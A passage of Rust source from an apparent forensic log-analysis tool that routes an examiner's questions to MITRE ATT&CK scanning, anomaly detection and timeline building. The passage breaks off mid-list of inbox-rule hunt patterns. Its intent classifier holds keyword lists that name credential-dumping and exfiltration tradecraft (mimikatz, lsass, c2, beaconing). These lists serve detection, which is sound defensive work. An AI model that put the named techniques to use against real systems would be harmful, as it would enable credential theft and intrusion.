use crate::commands::FileTarget;
use crate::db::{self, ColumnMeta};
use crate::intel::activity::{self, ActivityScanSummary};
use crate::intel::anomaly::{self, AnomalyScanSummary};
use crate::intel::matcher::{self, IntelScanSummary};
use crate::intel::query as guided_query;
use crate::intel::roles;
use crate::intel::time;
use anyhow::Result;
use rusqlite::Connection;
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet};

const MAX_TOP_VALUES: usize = 3;
const MAX_NARRATED_CHAINS: usize = 3;
const MAX_NARRATED_TECHNIQUES: usize = 5;
const MAX_NARRATED_ANOMALIES: usize = 5;
const MAX_CITED_ROWS: usize = 10;
const MAX_NARRATED_TIMELINE_EVENTS: usize = 40;

#[derive(Debug, Clone, Copy, Eq, PartialEq)]
pub enum AnalystIntent {
    Profile,
    Map,
    Chains,
    Report,
    Search,
    Timeline,
    Hunt,
}

impl AnalystIntent {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Profile => "profile",
            Self::Map => "map",
            Self::Chains => "chains",
            Self::Report => "report",
            Self::Search => "search",
            Self::Timeline => "timeline",
            Self::Hunt => "hunt",
        }
    }
}

fn find_ascii_case_insensitive(haystack: &str, needle: &str) -> Option<usize> {
    let needle_bytes = needle.as_bytes();
    let n_len = needle_bytes.len();
    if n_len == 0 {
        return Some(0);
    }
    let h_bytes = haystack.as_bytes();
    if h_bytes.len() < n_len {
        return None;
    }
    for (idx, _) in haystack.char_indices() {
        if idx + n_len <= h_bytes.len()
            && h_bytes[idx..idx + n_len].eq_ignore_ascii_case(needle_bytes)
        {
            return Some(idx);
        }
    }
    None
}

fn safe_truncate_str(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut boundary = max_bytes;
    while boundary > 0 && !s.is_char_boundary(boundary) {
        boundary -= 1;
    }
    &s[..boundary]
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct AnalystStep {
    pub step: String,
    pub status: String,
    pub detail: String,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct AnalystLine {
    pub text: String,
    pub rows: Vec<i64>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct AnalystSection {
    pub heading: String,
    pub lines: Vec<AnalystLine>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CorrelatedTimelineEvent {
    #[serde(alias = "fileName", alias = "file_name")]
    pub file_name: String,
    pub path: String,
    #[serde(alias = "rowNum", alias = "row_num")]
    pub row_num: i64,
    #[serde(default, alias = "epochMs", alias = "epoch_ms")]
    pub epoch_ms: Option<i64>,
    #[serde(default, alias = "utcText", alias = "utc_text")]
    pub utc_text: Option<String>,
    #[serde(default)]
    pub user: Option<String>,
    #[serde(default)]
    pub host: Option<String>,
    #[serde(default)]
    pub action: Option<String>,
    #[serde(default, alias = "rawDetails", alias = "raw_details")]
    pub details: Option<String>,
    #[serde(default, alias = "mitreTags", alias = "mitre_tags")]
    pub mitre_tags: Vec<String>,
    #[serde(default, alias = "rawFields", alias = "raw_fields")]
    pub raw_fields: HashMap<String, String>,
    #[serde(default)]
    pub platform: Option<String>,
    #[serde(default, alias = "logSource", alias = "log_source")]
    pub log_source: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct AnalystAnswer {
    pub intent: String,
    pub headline: String,
    pub sections: Vec<AnalystSection>,
    pub steps: Vec<AnalystStep>,
    pub report_requested: bool,
    pub use_guided_search: bool,
    pub scan: Option<IntelScanSummary>,
    pub anomalies: Option<AnomalyScanSummary>,
    pub activity: Option<ActivityScanSummary>,
    pub correlated_events: Option<Vec<CorrelatedTimelineEvent>>,
}

/// Classifies a free-text ask. Everything the analyst can answer itself runs the pipeline;
/// filter-shaped requests fall back to the existing guided search so the examiner keeps the
/// preview/accept audit flow they already know.
pub fn classify_ask(text: &str) -> AnalystIntent {
    let lower = text.to_lowercase();
    let words: Vec<&str> = lower
        .split(|c: char| !(c.is_alphanumeric() || c == '&' || c == '\''))
        .filter(|word| !word.is_empty())
        .collect();
    let has_word = |wanted: &[&str]| words.iter().any(|word| wanted.contains(word));
    let has_phrase = |wanted: &[&str]| wanted.iter().any(|phrase| lower.contains(phrase));

    // Explicit filter verbs stay with the guided search even when other keywords appear:
    // "filter this by the attacks of alice" is a query, not an analysis request.
    if has_word(&["filter", "filters"]) || has_phrase(&["search for", "show me rows", "rows where", "where "])
    {
        return AnalystIntent::Search;
    }
    if has_word(&["report", "reports", "export", "workbook", "xlsx", "writeup"])
        || has_phrase(&["write up", "write a summary document"])
    {
        return AnalystIntent::Report;
    }
    if has_word(&["timeline", "chronology"])
        || has_phrase(&["sequence of events", "timeline for", "timeline of"])
    {
        return AnalystIntent::Timeline;
    }
    if has_word(&[
        "chain",
        "chains",
        "chained",
        "story",
        "sequence",
        "correlate",
        "correlated",
        "correlation",
        "correlating",
        "progression",
        "trace",
    ]) || has_phrase(&["cross-file", "cross file", "across files", "across all files"]) {
        return AnalystIntent::Chains;
    }
    // Security and threat hunting keywords take precedence over generic summarization/profiling.
    // E.g., "summarize suspicious activity and map to MITRE" is a threat hunt/map, NOT a dumb profile.
    let has_hunt_topic = has_word(&[
        "inbox",
        "forward",
        "forwarding",
        "consent",
        "oauth",
        "powershell",
        "pwsh",
        "encoded",
        "mimikatz",
        "dump",
        "lsass",
        "rogue",
        "device",
        "devices",
        "persistence",
        "privilege",
        "escalation",
        "escalat",
        "exfiltration",
        "exfiltrat",
        "communication",
        "communications",
        "communicate",
        "c2",
        "beacon",
        "beaconing",
        "callback",
        "traffic",
        "network",
        "outbound",
        "tunnel",
        "connection",
        "connections",
        "evasion",
        "tamper",
        "brute",
        "spray",
    ]) || has_phrase(&[
        "rogue user",
        "rogue users",
        "rogue device",
        "rogue devices",
        "user agent",
        "abnormal user",
        "privilege escalation",
        "defense evasion",
        "data exfiltration",
        "suspicious activity",
        "password reset",
        "command and control",
        "external ip",
        "network traffic",
        "network connection",
        "outbound traffic",
        "c2 communication",
        "show me exfiltration",
        "show me communication",
        "exfiltration in all files",
        "communication in all files",
    ]);

    let has_security_terms = has_word(&[
        "mitre",
        "att&ck",
        "attack",
        "attacks",
        "technique",
        "techniques",
        "tactic",
        "tactics",
        "dfir",
        "map",
        "mapped",
        "mapping",
        "suspicious",
        "anomalies",
        "anomalous",
        "anomaly",
        "unusual",
        "malicious",
        "ioc",
        "iocs",
        "indicator",
        "indicators",
        "breach",
        "breaches",
        "compromise",
        "compromised",
    ]);

    if has_hunt_topic {
        return AnalystIntent::Hunt;
    }

    if has_security_terms {
        return AnalystIntent::Map;
    }

    if has_phrase(&[
        "what is in",
        "what's in",
        "whats in",
        "tell me about",
        "what happened",
        "what do we have",
        "row by row",
        "line by line",
        "every row",
        "each row",
        "what activity",
        "which activity",
        "activity is there",
        "all activity",
        "all the activity",
    ]) || has_word(&[
        "parse",
        "parsed",
        "parsing",
        "overview",
        "summary",
        "summarize",
        "summarise",
        "profile",
        "describe",
        "analyze",
        "analyse",
        "triage",
    ]) {
        return AnalystIntent::Profile;
    }

    AnalystIntent::Hunt
}

/// The analyst front door: takes a free-text ask, auto-runs whatever pipeline steps the
/// answer needs (data mapping, timestamp normalization when unambiguous, MITRE scan, chain
/// detection, wide-net anomaly scan), and composes a narrative built only from the computed
/// tables — every claim carries the source row numbers, nothing is invented.
pub fn ask(
    conn: &mut Connection,
    columns: &[ColumnMeta],
    ask_text: &str,
    mut on_progress: impl FnMut(&str),
) -> Result<AnalystAnswer> {
    let intent = classify_ask(ask_text);
    if intent == AnalystIntent::Search {
        return Ok(AnalystAnswer {
            intent: intent.as_str().to_string(),
            headline: "This reads like a filter/search request — use the guided search flow."
                .to_string(),
            sections: Vec::new(),
            steps: Vec::new(),
            report_requested: false,
            use_guided_search: true,
            scan: None,
            anomalies: None,
            activity: None,
            correlated_events: None,
        });
    }

    let mut steps = Vec::new();

    // Step 1: data mapping. Existing decisions (including rejections) are respected; the
    // detector only fills in what the examiner has not decided yet.
    on_progress("mapping");
    let had_roles = !load_active_roles(conn)?.is_empty();
    match roles::detect_column_roles(conn, columns) {
        Ok(suggestions) => {
            let described: Vec<String> = suggestions
                .iter()
                .filter(|suggestion| suggestion.status != "rejected")
                .map(|suggestion| format!("{}→{}", suggestion.role, suggestion.original_name))
                .collect();
            steps.push(AnalystStep {
                step: "data_mapping".to_string(),
                status: if had_roles { "reused" } else { "ran" }.to_string(),
                detail: if described.is_empty() {
                    "no column roles could be suggested".to_string()
                } else {
                    described.join(", ")
                },
            });
        }
        Err(error) => steps.push(AnalystStep {
            step: "data_mapping".to_string(),
            status: "failed".to_string(),
            detail: error.to_string(),
        }),
    }

    // Step 2: timestamp normalization — only when it needs no examiner judgment. Ambiguous
    // timezones/date conventions stay a human decision; the analyst says so instead of
    // guessing (same stance as the timeline feature itself).
    on_progress("timeline");
    match time::analyze_confirmed_timestamp_column(conn, columns) {
        Err(error) => steps.push(AnalystStep {
            step: "timeline".to_string(),
            status: "skipped".to_string(),
            detail: format!("no usable timestamp mapping: {error}"),
        }),
        Ok(analysis) => {
            if analysis.needs_timezone || analysis.needs_date_convention {
                let status = if row_time_available(conn)? {
                    "reused"
                } else {
                    "skipped"
                };
                steps.push(AnalystStep {
                    step: "timeline".to_string(),
                    status: status.to_string(),
                    detail: if status == "reused" {
                        "kept the previously normalized timeline; new normalization needs a timezone/date answer".to_string()
                    } else {
                        "timestamps need an examiner answer (timezone or date convention) before a timeline can be built".to_string()
                    },
                });
            } else if time::row_time_is_bound_to(conn, columns, &analysis.timestamp_column)
                .unwrap_or(false)
            {
                steps.push(AnalystStep {
                    step: "timeline".to_string(),
                    status: "reused".to_string(),
                    detail: format!(
                        "timeline already normalized from '{}'",
                        analysis.original_name
                    ),
                });
            } else {
                match time::normalize_timestamp_column_auto_fallback(conn, columns, Some("UTC"), Some("month_first")) {
                    Ok(summary) => steps.push(AnalystStep {
                        step: "timeline".to_string(),
                        status: "ran".to_string(),
                        detail: format!(
                            "normalized {} rows to UTC from '{}'",
                            summary.rows_written, summary.original_name
                        ),
                    }),
                    Err(error) => steps.push(AnalystStep {
                        step: "timeline".to_string(),
                        status: "failed".to_string(),
                        detail: error.to_string(),
                    }),
                }
            }
        }
    }

    // Step 3: MITRE scan + chain detection over the active evidence mappings.
    on_progress("mitre-scan");
    let mut scan_summary = None;
    let evidence_columns = guided_query::active_evidence_columns(conn)?;
    if evidence_columns.is_empty() {
        steps.push(AnalystStep {
            step: "mitre_scan".to_string(),
            status: "skipped".to_string(),
            detail: "no evidence columns are mapped (command line/process/file/host/text)"
                .to_string(),
        });
    } else {
        match matcher::scan_connection(conn, &evidence_columns, |_, _, _| {}) {
            Ok(summary) => {
                steps.push(AnalystStep {
                    step: "mitre_scan".to_string(),
                    status: "ran".to_string(),
                    detail: format!(
                        "{} matches on {} rows, {} chains",
                        summary.match_count,
                        summary.matched_rows,
                        summary.chains.len()
                    ),
                });
                scan_summary = Some(summary);
            }
            Err(error) => steps.push(AnalystStep {
                step: "mitre_scan".to_string(),
                status: "failed".to_string(),
                detail: error.to_string(),
            }),
        }
    }

    // Step 4: wide-net anomaly scan — independent of the curated library, tolerant of
    // false positives by design.
    on_progress("anomaly-scan");
    let mut anomaly_summary = None;
    match anomaly::scan_anomalies(conn, columns, |_, _, _| {}) {
        Ok(summary) => {
            steps.push(AnalystStep {
                step: "anomaly_scan".to_string(),
                status: "ran".to_string(),
                detail: format!(
                    "{} heuristic findings on {} rows",
                    summary.finding_count, summary.flagged_rows
                ),
            });
            anomaly_summary = Some(summary);
        }
        Err(error) => steps.push(AnalystStep {
            step: "anomaly_scan".to_string(),
            status: "failed".to_string(),
            detail: error.to_string(),
        }),
    }

    // Step 5: per-row activity classification — every row gets a label, so "what activity is
    // there row by row" can be answered about the whole file, not just the suspicious slice.
    on_progress("activity");
    let mut activity_summary = None;
    match activity::classify_rows(conn, columns, |_, _, _| {}) {
        Ok(summary) => {
            steps.push(AnalystStep {
                step: "activity".to_string(),
                status: "ran".to_string(),
                detail: format!(
                    "classified all {} rows into {} activity types",
                    summary.rows_classified,
                    summary.categories.len()
                ),
            });
            activity_summary = Some(summary);
        }
        Err(error) => steps.push(AnalystStep {
            step: "activity".to_string(),
            status: "failed".to_string(),
            detail: error.to_string(),
        }),
    }

    // Step 6: how many rows active ignore rules excluded from steps 3-5 above. Dataset-wide,
    // not specific to any one stage, so it's stated once here rather than repeated in each of
    // their details — by this point every stage above has run, so `_ignored_rows` is populated.
    on_progress("ignore-rules");
    match crate::intel::ignore_rules::ignored_rows_summary(conn) {
        Ok((rows_ignored, by_rule)) if rows_ignored > 0 => {
            let breakdown = by_rule
                .iter()
                .map(|rule| format!("{} ({})", rule.rule_name, rule.row_count))
                .collect::<Vec<_>>()
                .join(", ");
            steps.push(AnalystStep {
                step: "ignore_rules".to_string(),
                status: "ran".to_string(),
                detail: format!(
                    "{rows_ignored} row(s) excluded from analysis by active ignore rules: {breakdown}"
                ),
            });
        }
        Ok(_) => steps.push(AnalystStep {
            step: "ignore_rules".to_string(),
            status: "ran".to_string(),
            detail: "no rows excluded by ignore rules".to_string(),
        }),
        Err(error) => steps.push(AnalystStep {
            step: "ignore_rules".to_string(),
            status: "failed".to_string(),
            detail: error.to_string(),
        }),
    }

    on_progress("compose");
    let (hunt_sec, timeline_sec, hunt_summary, timeline_summary, matched_row_ids) = match intent {
        AnalystIntent::Timeline => {
            let keywords = extract_timeline_keywords(ask_text);
            let row_ids = find_matching_timeline_rows(conn, &keywords, columns)?;
            let (section, summary) = timeline_section(conn, columns, &keywords, &row_ids)?;
            (None, Some(section), None, summary, Some(row_ids))
        }
        AnalystIntent::Hunt => {
            let (topic_name, patterns) = resolve_hunt_patterns(ask_text);
            let row_ids = find_hunt_rows(conn, &patterns, columns)?;
            let hunt_sec = build_hunt_section(conn, columns, &topic_name, &patterns, &row_ids)?;
            let (tl_sec, tl_sum) = timeline_section(conn, columns, &patterns, &row_ids)?;
            (Some(hunt_sec), Some(tl_sec), Some((row_ids.len(), topic_name)), tl_sum, Some(row_ids))
        }
        _ => (None, None, None, None, None),
    };

    let sections = compose_sections(
        conn,
        columns,
        intent,
        hunt_sec,
        timeline_sec,
        scan_summary.as_ref(),
        anomaly_summary.as_ref(),
        activity_summary.as_ref(),
    )?;
    let headline = compose_headline(
        intent,
        scan_summary.as_ref(),
        anomaly_summary.as_ref(),
        timeline_summary.as_ref(),
        hunt_summary.as_ref(),
        activity_summary.as_ref(),
    );

    let correlated_events = matched_row_ids.as_ref().map(|rids| {
        extract_correlated_events_for_rows(conn, columns, rids, "Evidence", "")
    });

    Ok(AnalystAnswer {
        intent: intent.as_str().to_string(),
        headline,
        sections,
        steps,
        report_requested: intent == AnalystIntent::Report,
        use_guided_search: false,
        scan: scan_summary,
        anomalies: anomaly_summary,
        activity: activity_summary,
        correlated_events,
    })
}

fn compose_headline(
    intent: AnalystIntent,
    scan: Option<&IntelScanSummary>,
    anomalies: Option<&AnomalyScanSummary>,
    timeline_summary: Option<&(usize, String, String)>,
    hunt_summary: Option<&(usize, String)>,
    activity: Option<&ActivityScanSummary>,
) -> String {
    if intent == AnalystIntent::Hunt {
        if let Some((count, topic)) = hunt_summary {
            if *count > 0 {
                return format!("Investigative Hunt: {count} event(s) identified for '{topic}'.");
            } else {
                return format!("Investigative Hunt: No events matching '{topic}' were found in this dataset.");
            }
        }
    }

    if intent == AnalystIntent::Timeline {
        if let Some((count, kw_desc, duration)) = timeline_summary {
            if *count > 0 {
                let dur = if duration.is_empty() {
                    String::new()
                } else {
                    format!(" spanning {duration}")
                };
                return format!(
                    "Chronological timeline: {count} events identified for {kw_desc}{dur}."
                );
            } else {
                return format!(
                    "No events found matching {kw_desc}. Broaden the keywords or verify data mapping."
                );
            }
        }
    }

    if let Some(scan) = scan {
        if let Some(chain) = scan.chains.first() {
            let host = chain
                .host
                .as_deref()
                .map(|host| format!(" on host {host}"))
                .unwrap_or_default();
            return format!(
                "Chained attack activity{host}: {} tactics ({}) across {} rows.",
                chain.tactic_count,
                chain.tactic_names.join(", "),
                chain.row_count
            );
        }
    }

    if intent == AnalystIntent::Profile {
        if let Some(act) = activity {
            return format!(
                "Dataset overview: {} rows analyzed and classified into {} activity types.",
                act.rows_classified,
                act.categories.len()
            );
        }
    }

    if intent == AnalystIntent::Chains {
        return "No multi-tactic attack chain identified across the dataset within any one-hour time window.".to_string();
    }

    if intent == AnalystIntent::Map {
        if let Some(scan) = scan {
            if scan.match_count > 0 {
                let top_tactic = scan
                    .tactics
                    .first()
                    .map(|tactic| format!(" — most active tactic: {}", tactic.name))
                    .unwrap_or_default();
                return format!(
                    "{} MITRE-mapped findings on {} rows across {} tactics{top_tactic}.",
                    scan.match_count, scan.matched_rows, scan.tactics.len()
                );
            } else {
                return "No curated MITRE ATT&CK matches found in active evidence columns.".to_string();
            }
        }
    }

    if let Some(scan) = scan {
        if scan.match_count > 0 {
            let top_tactic = scan
                .tactics
                .first()
                .map(|tactic| format!(" — most active tactic: {}", tactic.name))
                .unwrap_or_default();
            return format!(
                "{} MITRE-mapped findings on {} rows, no multi-tactic chain within one time window{top_tactic}.",
                scan.match_count, scan.matched_rows
            );
        }
    }
    if let Some(anomalies) = anomalies {
        if anomalies.flagged_rows > 0 {
            return format!(
                "No curated MITRE matches; the wide-net heuristic layer flagged {} rows worth reviewing.",
                anomalies.flagged_rows
            );
        }
    }
    "Nothing notable found: no MITRE-mapped matches, no attack chains, and no heuristic anomalies."
        .to_string()
}

fn build_activity_section(activity: &ActivityScanSummary) -> AnalystSection {
    let mut lines = Vec::new();
    lines.push(AnalystLine {
        text: format!(
            "All {} rows classified into {} activity types.",
            activity.rows_classified,
            activity.categories.len()
        ),
        rows: Vec::new(),
    });
    for category in &activity.categories {
        let share = if activity.rows_classified > 0 {
            (category.row_count as f64 / activity.rows_classified as f64) * 100.0
        } else {
            0.0
        };
        let top = if category.top_details.is_empty() {
            String::new()
        } else {
            let described: Vec<String> = category
                .top_details
                .iter()
                .map(|detail| format!("'{}' ({} rows)", detail.detail, detail.row_count))
                .collect();
            format!(" Most common: {}.", described.join(", "))
        };
        lines.push(AnalystLine {
            text: format!(
                "{}: {} rows ({share:.1}%).{top}",
                category.label, category.row_count
            ),
            rows: Vec::new(),
        });
    }
    AnalystSection {
        heading: "Activity, row by row".to_string(),
        lines,
    }
}

fn build_mitre_section(conn: &Connection, scan: &IntelScanSummary) -> Result<AnalystSection> {
    let mut lines = Vec::new();
    if scan.match_count == 0 {
        lines.push(AnalystLine {
            text: "No curated-library matches. The library is curated rather than exhaustive — check the anomaly section for wide-net signals.".to_string(),
            rows: Vec::new(),
        });
    } else {
        lines.push(AnalystLine {
            text: format!(
                "{} matches on {} rows across {} tactics.",
                scan.match_count,
                scan.matched_rows,
                scan.tactics.len()
            ),
            rows: Vec::new(),
        });
        for technique in scan.techniques.iter().take(MAX_NARRATED_TECHNIQUES) {
            let rows = technique_sample_rows(conn, &technique.id)?;
            lines.push(AnalystLine {
                text: format!(
                    "{} ({}): {} rows.",
                    technique.name, technique.id, technique.row_count
                ),
                rows,
            });
        }
    }
    Ok(AnalystSection {
        heading: "MITRE ATT&CK mapping".to_string(),
        lines,
    })
}

fn build_chains_section(scan: &IntelScanSummary) -> AnalystSection {
    let mut chain_lines = Vec::new();
    for chain in scan.chains.iter().take(MAX_NARRATED_CHAINS) {
        let host = chain
            .host
            .as_deref()
            .map(|host| format!("on host {host}"))
            .unwrap_or_else(|| "with no host mapping".to_string());
        let window = match (chain.start_epoch_ms, chain.end_epoch_ms) {
            (Some(start), Some(end)) => {
                format!(" between {} and {}", format_utc(start), format_utc(end))
            }
            _ => String::new(),
        };
        chain_lines.push(AnalystLine {
            text: format!(
                "Candidate cluster {} {host}{window}: {} across {} records (maximum rule score {}; not a confirmed attack). Techniques: {}.",
                chain.chain_id,
                chain.tactic_names.join(", "),
                chain.row_count,
                chain.score,
                chain.technique_names.join(", ")
            ),
            rows: chain.sample_rows.iter().copied().take(MAX_CITED_ROWS).collect(),
        });
    }
    if chain_lines.is_empty() {
        chain_lines.push(AnalystLine {
            text: "No candidate chain meets the confirmed-host, normalized-time and independently supported behavioral-evidence requirements. Keyword leads remain available.".to_string(),
            rows: Vec::new(),
        });
    }
    AnalystSection {
        heading: "Attack chains".to_string(),
        lines: chain_lines,
    }
}

fn build_anomalies_section(anomalies: &AnomalyScanSummary) -> AnalystSection {
    let mut lines = Vec::new();
    if anomalies.flagged_rows == 0 {
        lines.push(AnalystLine {
            text: "The wide-net heuristic layer found nothing beyond the curated library.".to_string(),
            rows: Vec::new(),
        });
    } else {
        lines.push(AnalystLine {
            text: format!(
                "Wide-net heuristics (false positives expected by design) flagged {} findings on {} rows.",
                anomalies.finding_count, anomalies.flagged_rows
            ),
            rows: Vec::new(),
        });
        let categories: Vec<String> = anomalies
            .categories
            .iter()
            .map(|category| format!("{} ({} rows)", category.label, category.row_count))
            .collect();
        if !categories.is_empty() {
            lines.push(AnalystLine {
                text: format!("Categories: {}.", categories.join(", ")),
                rows: Vec::new(),
            });
        }
        for row in anomalies.top_rows.iter().take(MAX_NARRATED_ANOMALIES) {
            lines.push(AnalystLine {
                text: format!("Row {}: {}.", row.row_num, row.top_reason),
                rows: vec![row.row_num],
            });
        }
    }
    AnalystSection {
        heading: "Anomalies (heuristic)".to_string(),
        lines,
    }
}

fn compose_sections(
    conn: &Connection,
    columns: &[ColumnMeta],
    intent: AnalystIntent,
    hunt_section: Option<AnalystSection>,
    timeline_section: Option<AnalystSection>,
    scan: Option<&IntelScanSummary>,
    anomalies: Option<&AnomalyScanSummary>,
    activity: Option<&ActivityScanSummary>,
) -> Result<Vec<AnalystSection>> {
    if intent == AnalystIntent::Timeline {
        if let Some(tl) = timeline_section {
            return Ok(vec![tl]);
        }
    }

    if intent == AnalystIntent::Hunt {
        let mut secs = Vec::new();
        if let Some(hs) = hunt_section {
            secs.push(hs);
        }
        if let Some(tl) = timeline_section {
            secs.push(tl);
        }
        return Ok(secs);
    }

    let mut sections = Vec::new();

    match intent {
        AnalystIntent::Timeline | AnalystIntent::Hunt => {
            // Handled above
        }
        AnalystIntent::Profile => {
            sections.push(dataset_section(conn, columns)?);
            if let Some(activity) = activity {
                sections.push(build_activity_section(activity));
            }
        }
        AnalystIntent::Map => {
            if let Some(scan) = scan {
                sections.push(build_mitre_section(conn, scan)?);
                sections.push(build_chains_section(scan));
            }
            if let Some(anomalies) = anomalies {
                if anomalies.flagged_rows > 0 {
                    sections.push(build_anomalies_section(anomalies));
                }
            }
        }
        AnalystIntent::Chains => {
            if let Some(scan) = scan {
                sections.push(build_chains_section(scan));
                sections.push(build_mitre_section(conn, scan)?);
            }
            if let Some(anomalies) = anomalies {
                sections.push(build_anomalies_section(anomalies));
            }
        }
        AnalystIntent::Report | AnalystIntent::Search => {
            sections.push(dataset_section(conn, columns)?);
            if let Some(activity) = activity {
                sections.push(build_activity_section(activity));
            }
            if let Some(scan) = scan {
                sections.push(build_mitre_section(conn, scan)?);
                sections.push(build_chains_section(scan));
            }
            if let Some(anomalies) = anomalies {
                sections.push(build_anomalies_section(anomalies));
            }
        }
    }

    Ok(sections)
}

fn dataset_section(conn: &Connection, columns: &[ColumnMeta]) -> Result<AnalystSection> {
    let mut lines = Vec::new();
    if let Ok(info) = db::load_import_info(conn) {
        let file_name = std::path::Path::new(&info.source_path)
            .file_name()
            .map(|name| name.to_string_lossy().to_string())
            .unwrap_or_else(|| info.source_path.clone());
        lines.push(AnalystLine {
            text: format!(
                "{} rows, {} columns from '{}' (sheet '{}').",
                info.row_count,
                columns.len(),
                file_name,
                info.sheet_name
            ),
            rows: Vec::new(),
        });
    }

    let roles = load_active_roles(conn)?;
    if !roles.is_empty() {
        let described: Vec<String> = roles
            .iter()
            .map(|(role, sql_name)| {
                let original = columns
                    .iter()
                    .find(|column| &column.sql_name == sql_name)
                    .map(|column| column.original_name.as_str())
                    .unwrap_or(sql_name.as_str());
                format!("{role}: {original}")
            })
            .collect();
        lines.push(AnalystLine {
            text: format!("Column mapping — {}.", described.join(", ")),
            rows: Vec::new(),
        });
    }

    if let Some((start, end)) = time_range(conn)? {
        lines.push(AnalystLine {
            text: format!(
                "Events span {} to {} (UTC).",
                format_utc(start),
                format_utc(end)
            ),
            rows: Vec::new(),
        });
    }

    let role_map: HashMap<String, String> = roles.into_iter().collect();
    for (role, label) in [("user", "Users"), ("host", "Hosts")] {
        if let Some(sql_name) = role_map.get(role) {
            let top = top_values(conn, sql_name)?;
            if !top.is_empty() {
                let described: Vec<String> = top
                    .iter()
                    .map(|(value, count)| format!("{value} ({count} rows)"))
                    .collect();
                lines.push(AnalystLine {
                    text: format!("{label}: {}.", described.join(", ")),
                    rows: Vec::new(),
                });
            }
        }
    }

    Ok(AnalystSection {
        heading: "Dataset".to_string(),
        lines,
    })
}

fn load_active_roles(conn: &Connection) -> Result<Vec<(String, String)>> {
    if !table_exists(conn, "_column_roles")? {
        return Ok(Vec::new());
    }
    let mut stmt = conn.prepare(
        "SELECT role, sql_name FROM _column_roles
         WHERE status IN ('suggested', 'confirmed')
         ORDER BY role",
    )?;
    let rows = stmt
        .query_map([], |row| Ok((row.get(0)?, row.get(1)?)))?
        .collect::<rusqlite::Result<Vec<_>>>()?;
    Ok(rows)
}

pub(crate) fn row_time_available(conn: &Connection) -> Result<bool> {
    if !table_exists(conn, "_row_time")? {
        return Ok(false);
    }
    let count: i64 = conn.query_row("SELECT COUNT(*) FROM _row_time", [], |row| row.get(0))?;
    Ok(count > 0)
}

fn time_range(conn: &Connection) -> Result<Option<(i64, i64)>> {
    if !row_time_available(conn)? {
        return Ok(None);
    }
    let range: (Option<i64>, Option<i64>) = conn.query_row(
        "SELECT MIN(epoch_ms), MAX(epoch_ms) FROM _row_time",
        [],
        |row| Ok((row.get(0)?, row.get(1)?)),
    )?;
    Ok(match range {
        (Some(start), Some(end)) => Some((start, end)),
        _ => None,
    })
}

fn top_values(conn: &Connection, sql_name: &str) -> Result<Vec<(String, i64)>> {
    let ident = db::quote_ident(sql_name);
    let mut stmt = conn.prepare(&format!(
        "SELECT {ident}, COUNT(*) FROM rows
         WHERE {ident} IS NOT NULL AND TRIM({ident}) != ''
         GROUP BY {ident}
         ORDER BY COUNT(*) DESC
         LIMIT {MAX_TOP_VALUES}"
    ))?;
    let rows = stmt
        .query_map([], |row| Ok((row.get::<_, String>(0)?, row.get(1)?)))?
        .collect::<rusqlite::Result<Vec<_>>>()?;
    Ok(rows)
}

fn technique_sample_rows(conn: &Connection, technique_id: &str) -> Result<Vec<i64>> {
    let mut stmt = conn.prepare(
        "SELECT DISTINCT row_num FROM _intel_match
         WHERE technique_id = ?1
         ORDER BY score DESC, row_num ASC
         LIMIT 3",
    )?;
    let rows = stmt
        .query_map([technique_id], |row| row.get(0))?
        .collect::<rusqlite::Result<Vec<_>>>()?;
    Ok(rows)
}

fn format_utc(epoch_ms: i64) -> String {
    chrono::DateTime::from_timestamp_millis(epoch_ms)
        .map(|dt| dt.format("%Y-%m-%d %H:%M:%S UTC").to_string())
        .unwrap_or_else(|| format!("epoch {epoch_ms}ms"))
}

fn table_exists(conn: &Connection, name: &str) -> Result<bool> {
    let exists: i64 = conn.query_row(
        "SELECT EXISTS(SELECT 1 FROM sqlite_master WHERE type = 'table' AND name = ?1)",
        [name],
        |row| row.get(0),
    )?;
    Ok(exists != 0)
}

pub fn extract_timeline_keywords(ask_text: &str) -> Vec<String> {
    let lower = ask_text.to_lowercase();
    let cleaned = lower
        .replace("timeline for", " ")
        .replace("timeline of", " ")
        .replace("sequence of events for", " ")
        .replace("sequence of events", " ")
        .replace("chronology for", " ")
        .replace("chronology of", " ")
        .replace("timeline", " ")
        .replace("chronology", " ")
        .replace("generate", " ")
        .replace("create", " ")
        .replace("build", " ")
        .replace("show me", " ")
        .replace("events for", " ");

    let stop_words = [
        "for", "of", "the", "in", "and", "or", "with", "events", "event",
        "to", "a", "an", "show", "me", "by", "on", "from", "at", "all", "row", "rows",
    ];

    let mut keywords = Vec::new();
    for part in cleaned.split([',', ';', '\n', '\r']) {
        let tokens: Vec<&str> = part
            .split_whitespace()
            .filter(|t| !stop_words.contains(t) && t.len() > 1)
            .collect();
        for token in tokens {
            if !keywords.iter().any(|k: &String| k.eq_ignore_ascii_case(token)) {
                keywords.push(token.to_string());
            }
        }
    }
    keywords
}

fn format_duration_ms(duration_ms: i64) -> String {
    let secs = (duration_ms / 1000).max(0);
    if secs < 60 {
        format!("{secs}s")
    } else if secs < 3600 {
        let mins = secs / 60;
        let rem_secs = secs % 60;
        if rem_secs == 0 {
            format!("{mins}m")
        } else {
            format!("{mins}m {rem_secs}s")
        }
    } else if secs < 86400 {
        let hours = secs / 3600;
        let rem_mins = (secs % 3600) / 60;
        if rem_mins == 0 {
            format!("{hours}h")
        } else {
            format!("{hours}h {rem_mins}m")
        }
    } else {
        let days = secs / 86400;
        let rem_hours = (secs % 86400) / 3600;
        format!("{days}d {rem_hours}h")
    }
}

pub fn resolve_hunt_patterns(ask_text: &str) -> (String, Vec<String>) {
    let lower = ask_text.to_lowercase();
    let mut topics = Vec::new();
    let mut patterns = Vec::new();

    let has_inbox = lower.contains("inbox")
        || lower.contains("forward")
        || lower.contains("mail rule")
        || lower.contains("transport rule")
        || lower.contains("inboxrule")
        || lower.contains("mailbox")
        || lower.contains("rule");

    if has_inbox {
        topics.push("Inbox Rules & Mail Forwarding");
        patterns.extend([
            "New-InboxRule".to_string(),
            "Set-InboxRule".to_string(),
            "Update-InboxRule".to_string(),
            "Enable-InboxRule".to_string(),
